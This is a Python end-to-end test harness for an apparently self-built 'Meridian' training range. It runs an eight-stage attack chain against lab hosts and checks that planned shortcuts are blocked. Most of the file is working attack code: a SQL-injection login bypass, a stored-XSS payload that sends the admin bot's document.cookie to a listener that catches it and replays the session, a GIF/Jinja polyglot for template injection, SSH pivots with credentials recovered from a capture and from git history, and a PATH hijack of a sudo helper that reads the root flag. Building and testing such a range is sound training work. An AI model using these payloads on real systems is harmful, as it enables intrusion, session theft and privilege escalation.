#!/usr/bin/env python3
"""End-to-end solve of the Meridian range.

Boots the range (optional), follows the intended eight-stage chain over HTTP and
SSH, and asserts each of the three flags. Then runs the negative tests — the
shortcuts flagged in the design review (§7.5 F1–F8) — which MUST fail.

Run modes:
  - Default: if the range is not reachable, SKIP cleanly (exit 0) so `make test`
    stays green without VMs.
  - MERIDIAN_E2E=1: require a reachable range; a missing range or any failed
    assertion is a hard failure.
  - --boot: `vagrant up` the Lite profile first (implies E2E).

Config (IPs, flags, credentials) comes from the build: the generated secrets in
artifacts/out/secrets.generated.yml, or derived from artifacts/chain.yml.
"""
import argparse
import http.server
import os
import re
import socket
import subprocess
import sys
import threading
import time
from pathlib import Path

import yaml

# Results use arrows (-> etc.); make stdout UTF-8 so a legacy Windows console
# (cp1252) does not crash the harness on those characters.
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="replace")
    except (AttributeError, ValueError):
        pass

REPO = Path(__file__).resolve().parents[1]
HOSTS = {"dmz": "10.10.10.10", "internal": "10.10.10.20",
         "defender": "10.10.10.30", "operator": "10.10.10.1"}

# Endpoints are overridable so the solver can run from the operator on the
# segment OR through a DMZ-foothold tunnel (host kept off the segment):
#   MERIDIAN_PORTAL         portal base URL          (default http://<dmz>)
#   MERIDIAN_INTERNAL_SSH   host:port for the pivot  (default <internal>:22)
#   MERIDIAN_OPERATOR       beacon/listener target   (default <operator>)
from urllib.parse import urlparse  # noqa: E402
PORTAL = os.environ.get("MERIDIAN_PORTAL", f"http://{HOSTS['dmz']}")
PORTAL_HOST = urlparse(PORTAL).hostname or HOSTS["dmz"]
PORTAL_PORT = urlparse(PORTAL).port or 80
_int = os.environ.get("MERIDIAN_INTERNAL_SSH", f"{HOSTS['internal']}:22")
INT_HOST, INT_PORT = _int.rsplit(":", 1)[0], int(_int.rsplit(":", 1)[1])
OPERATOR = os.environ.get("MERIDIAN_OPERATOR", HOSTS["operator"])

results = []  # (name, status, detail) where status in {PASS, FAIL, SKIP}
_last_t = [time.perf_counter()]  # for per-result timing (stages run sequentially)


def record(name, status, detail=""):
    now = time.perf_counter()
    dt = now - _last_t[0]
    _last_t[0] = now
    results.append((name, status, detail))
    print(f"  [{status:4}] {name}  ({dt:4.1f}s)" + (f" — {detail}" if detail else ""))


def expect(name, cond, detail=""):
    record(name, "PASS" if cond else "FAIL", detail)
    return bool(cond)


def expect_fail(name, cond_blocked, detail=""):
    """Negative test: cond_blocked must be True (the shortcut was blocked)."""
    record(name, "PASS" if cond_blocked else "FAIL", detail)
    return bool(cond_blocked)


# ---------------------------------------------------------------- config

def load_config():
    gen = REPO / "artifacts" / "out" / "secrets.generated.yml"
    if gen.exists():
        return yaml.safe_load(gen.read_text(encoding="utf-8"))
    chain = REPO / "artifacts" / "chain.yml"
    if chain.exists():
        seed = str(yaml.safe_load(chain.read_text(encoding="utf-8")).get("seed", "")).strip()
        if seed and not seed.startswith("REPLACE"):
            sys.path.insert(0, str(REPO / "artifacts"))
            from derive import Secrets
            return Secrets(seed).as_dict()
    return None


def reachable(host, port, timeout=3):
    try:
        with socket.create_connection((host, port), timeout):
            return True
    except OSError:
        return False


def maybe_boot(do_boot):
    if not do_boot:
        return
    print("[*] vagrant up (lite)…")
    subprocess.run(["vagrant", "up"], cwd=str(REPO / "infra" / "vagrant"),
                   env=dict(os.environ, MERIDIAN_PROFILE="lite"), check=True)
    for _ in range(60):
        if reachable(PORTAL_HOST, PORTAL_PORT):
            return
        time.sleep(5)


# ---------------------------------------------------------------- helpers

def http_session():
    import requests
    s = requests.Session()
    s.trust_env = False
    return s


def ssh(host, user, password, command, timeout=30, port=22):
    """Run a command over SSH; return (exit_status, stdout, stderr)."""
    import paramiko
    cli = paramiko.SSHClient()
    cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    cli.connect(host, port=port, username=user, password=password, timeout=timeout,
                allow_agent=False, look_for_keys=False)
    try:
        _in, out, err = cli.exec_command(command, timeout=timeout)
        status = out.channel.recv_exit_status()
        return status, out.read().decode(errors="replace"), err.read().decode(errors="replace")
    finally:
        cli.close()


def issh(user, password, command, timeout=30):
    """SSH to meridian-internal at the configured endpoint (pivots via DMZ when
    MERIDIAN_INTERNAL_SSH points at a tunnel)."""
    return ssh(INT_HOST, user, password, command, timeout=timeout, port=INT_PORT)


class ExfilListener:
    """Catch the admin bot's beacon (Stage 2)."""
    def __init__(self, port=8099):
        self.port = port
        self.captured = []
        outer = self

        class H(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                outer.captured.append(self.path)
                self.send_response(200)
                self.end_headers()

            def log_message(self, *a):
                pass

        self.httpd = http.server.HTTPServer(("0.0.0.0", port), H)

    def __enter__(self):
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()
        return self

    def __exit__(self, *a):
        self.httpd.shutdown()


# ---------------------------------------------------------------- positive chain

def run_chain(cfg):
    sess = http_session()

    # Stage 1 — SQLi login bypass → agent session.
    r = sess.post(f"{PORTAL}/login",
                  data={"username": "agent01' -- ", "password": "x"}, timeout=15)
    expect("stage1 sqli bypass → agent session",
           "Welcome back" in r.text, "agent portal reached")

    # Stage 2 — stored XSS → the admin bot's session cookie is exfiltrated; we
    # replay it to reach the admin area and read the web flag.
    import urllib.parse
    op, port = OPERATOR, 8099
    payload = ("<script>new Image().src='http://%s:%d/x?c='+encodeURIComponent(document.cookie)</script>"
               % (op, port))
    stolen = None
    with ExfilListener(port) as lst:
        sess.post(f"{PORTAL}/portal/shipment/MRD-48213/notes",
                  data={"body": payload}, timeout=15)
        for _ in range(90):               # wait out the bot's timer
            for path in lst.captured:
                q = urllib.parse.parse_qs(urllib.parse.urlparse(path).query)
                cookie = urllib.parse.unquote(q.get("c", [""])[0])
                m = re.search(r"session=([^;]+)", cookie)
                if m:
                    stolen = m.group(1)
                    break
            if stolen:
                break
            time.sleep(2)
    if stolen:
        sess.cookies.set("session", stolen, domain=PORTAL_HOST)
    r = sess.get(f"{PORTAL}/admin/dashboard", timeout=15)
    m = re.search(r"MERIDIAN\{web_[^}]+\}", r.text)
    expect("stage2 web flag via XSS cookie theft",
           bool(m) and m.group(0) == cfg["web_flag"], (m and m.group(0)) or "no admin cookie captured")

    # Stage 3 — craft a GIF/Jinja polyglot, upload it as admin, trigger the
    # preview (the SSTI sink) and confirm it executed.
    poly = b"GIF89a" + bytes([1, 0, 1, 0, 0, 0, 0]) + b"{{7*7}}"
    up = sess.post(f"{PORTAL}/admin/upload",
                   files={"template": ("label.gif", poly, "image/gif")},
                   timeout=15)
    expect("stage3 polyglot upload → SSTI executes",
           up.status_code < 400 and "49" in up.text, "preview rendered {{7*7}}")

    # Stage 4 — recover svc-sync from the capture (host-side, needs the Stage-3 shell).
    # Verified here against the generated capture via the solver.
    sys.path.insert(0, str(REPO / "solutions" / "solvers"))
    pcap = REPO / "artifacts" / "out" / "sync.pcap"
    if pcap.exists():
        import solve_pcap
        user, pw = solve_pcap.solve(str(pcap))
        expect("stage4 pcap → svc-sync creds", pw == cfg["svc_sync_password"], f"{user}")
    else:
        record("stage4 pcap → svc-sync creds", "SKIP", "no generated capture")

    # Stage 5 — pivot to internal as svc-sync → user flag.
    st, out, _ = issh("svc-sync", cfg["svc_sync_password"],
                     "cat ~/user.txt")
    expect("stage5 pivot → user flag", st == 0 and out.strip() == cfg["user_flag"], out.strip())

    # Stage 6 — recover ops-deploy from git history, pivot.
    st, out, _ = issh("svc-sync", cfg["svc_sync_password"],
                     "git -C /opt/src/meridian-infra log -p -- deploy/release.sh")
    m = re.search(r'OPS_DEPLOY_PW="([^"]+)"', out)
    expect("stage6 git history → ops-deploy", bool(m) and m.group(1) == cfg["ops_deploy_password"])

    # Stage 7 — decrypt the vault as ops-deploy → svc-admin.
    st, out, _ = issh("ops-deploy", cfg["ops_deploy_password"],
                     f"python3 /opt/vault/unlock.py {cfg['vault_pin']} /opt/vault/secrets.bin")
    expect("stage7 vault → svc-admin", st == 0 and cfg["svc_admin_password"] in out, out.strip())

    # Stage 8 — PATH-hijack the sudo helper → root flag.
    exploit = (
        "set -e; d=$(mktemp -d); "
        "printf '#!/bin/bash\\ncp /root/root.txt '$d'/r.txt; chmod 644 '$d'/r.txt\\n' > $d/tar; "
        "chmod +x $d/tar; PATH=$d:$PATH sudo /usr/local/bin/meridian-maint >/dev/null 2>&1 || true; "
        "cat $d/r.txt"
    )
    st, out, _ = issh("svc-admin", cfg["svc_admin_password"], exploit)
    expect("stage8 PATH hijack → root flag", out.strip() == cfg["root_flag"], out.strip())


# ---------------------------------------------------------------- negatives (must fail)

def run_negatives(cfg):
    sess = http_session()

    # F1 — a UNION injection must NOT authenticate or escalate to admin.
    r = sess.post(f"{PORTAL}/login",
                  data={"username": "' UNION SELECT password_hash FROM staff -- ", "password": "x"},
                  timeout=15, allow_redirects=True)
    expect_fail("F1 UNION does not authenticate",
                "Welcome back" not in r.text and "build token" not in r.text.lower())

    # F1/F2 — the web flag is not extractable without the admin session.
    r = sess.get(f"{PORTAL}/admin/dashboard", timeout=15, allow_redirects=False)
    expect_fail("F2 plain GET /admin is gated",
                r.status_code in (301, 302, 401, 403) and "MERIDIAN{" not in r.text)

    # F6 — ticket submission requires an authenticated agent session.
    fresh = http_session()
    r = fresh.post(f"{PORTAL}/portal/shipment/MRD-48213/notes",
                   data={"body": "x"}, timeout=15, allow_redirects=False)
    expect_fail("F6 note submit requires auth", r.status_code in (301, 302, 401, 403))

    # F6 — attack artifacts are not served over HTTP.
    blocked = True
    for p in ("/static/secrets.bin", "/static/creds.enc", "/var/backups/ops/sync.pcap"):
        if sess.get(f"{PORTAL}{p}", timeout=10).status_code == 200:
            blocked = False
    expect_fail("F6 attack artifacts not web-served", blocked)

    # F3 — the leaked backup reveals the SQLi but no admin creds / internal password.
    r = sess.get(f"{PORTAL}/static/legacy/portal_login.py.bak", timeout=10)
    leak = r.text if r.status_code == 200 else ""
    expect_fail("F3 backup leaks no privileged creds",
                cfg["portal_admin_password"] not in leak
                and cfg["svc_sync_password"] not in leak
                and cfg["web_flag"] not in leak)

    # F4 — svc-sync cannot read the ops-deploy vault (gating between stages 6 and 7).
    st, _, _ = issh("svc-sync", cfg["svc_sync_password"],
                   "cat /opt/vault/secrets.bin")
    expect_fail("F4 svc-sync cannot read the vault", st != 0)

    # F5 — svc-admin has only the one sudo command, no general sudo, no password route.
    st, out, _ = issh("svc-admin", cfg["svc_admin_password"], "sudo -n -l")
    only_helper = "meridian-maint" in out and "(ALL" not in out and "ALL : ALL" not in out
    st2, _, _ = issh("svc-admin", cfg["svc_admin_password"], "sudo -n -i id")
    expect_fail("F5 no general sudo for svc-admin", only_helper and st2 != 0)


# ---------------------------------------------------------------- main

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--boot", action="store_true", help="vagrant up before testing")
    args = ap.parse_args()

    forced = os.environ.get("MERIDIAN_E2E") == "1" or args.boot
    cfg = load_config()
    if cfg is None or "web_flag" not in cfg:
        msg = "range not built (no flags) — build with `make artifacts` to run E2E"
        print(f"SKIP: {msg}")
        return 1 if forced else 0

    maybe_boot(args.boot)

    if not reachable(PORTAL_HOST, PORTAL_PORT):
        print("SKIP: range not reachable (bring it up with `make start-lite`, or set MERIDIAN_E2E=1 --boot)")
        return 1 if forced else 0

    print("[*] Positive chain:")
    try:
        run_chain(cfg)
        print("[*] Negative tests (shortcuts must be blocked):")
        run_negatives(cfg)
    except Exception as exc:  # a broken connection mid-run is a real failure
        record("harness", "FAIL", f"{type(exc).__name__}: {exc}")

    failed = [n for n, s, _ in results if s == "FAIL"]
    passed = sum(1 for _, s, _ in results if s == "PASS")
    print(f"\n{passed} passed, {len(failed)} failed, "
          f"{sum(1 for _, s, _ in results if s == 'SKIP')} skipped")
    if failed:
        print("FAILED:", ", ".join(failed))
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
